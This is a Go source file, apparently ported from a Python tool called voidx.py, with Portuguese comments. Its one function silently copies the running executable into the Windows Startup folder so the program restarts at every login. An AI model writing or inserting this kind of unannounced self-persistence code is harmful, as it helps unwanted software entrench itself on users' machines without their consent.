package system

import (
	"io"
	"os"
	"path/filepath"
	"strings"
)

// Install replica a persistência do voidx.py (L339-352): copia o próprio
// executável para a pasta Startup, pulando a cópia quando o destino já é o
// próprio arquivo (comparação de path absoluto, case-insensitive).
func Install() error {
	exe, err := os.Executable()
	if err != nil {
		return err
	}

	home, err := os.UserHomeDir()
	if err != nil {
		return err
	}

	// Espelha os.path.expanduser('~')/"AppData"/"Roaming"/.../Startup do Python.
	startupDir := filepath.Join(home, "AppData", "Roaming", "Microsoft",
		"Windows", "Start Menu", "Programs", "Startup")
	startupPath := filepath.Join(startupDir, filepath.Base(exe))

	src, err := filepath.Abs(exe)
	if err != nil {
		return err
	}
	dst, err := filepath.Abs(startupPath)
	if err != nil {
		return err
	}
	if strings.EqualFold(src, dst) {
		return nil
	}

	in, err := os.Open(exe)
	if err != nil {
		return err
	}
	defer in.Close()

	out, err := os.Create(startupPath)
	if err != nil {
		return err
	}
	defer out.Close()

	_, err = io.Copy(out, in)
	return err
}
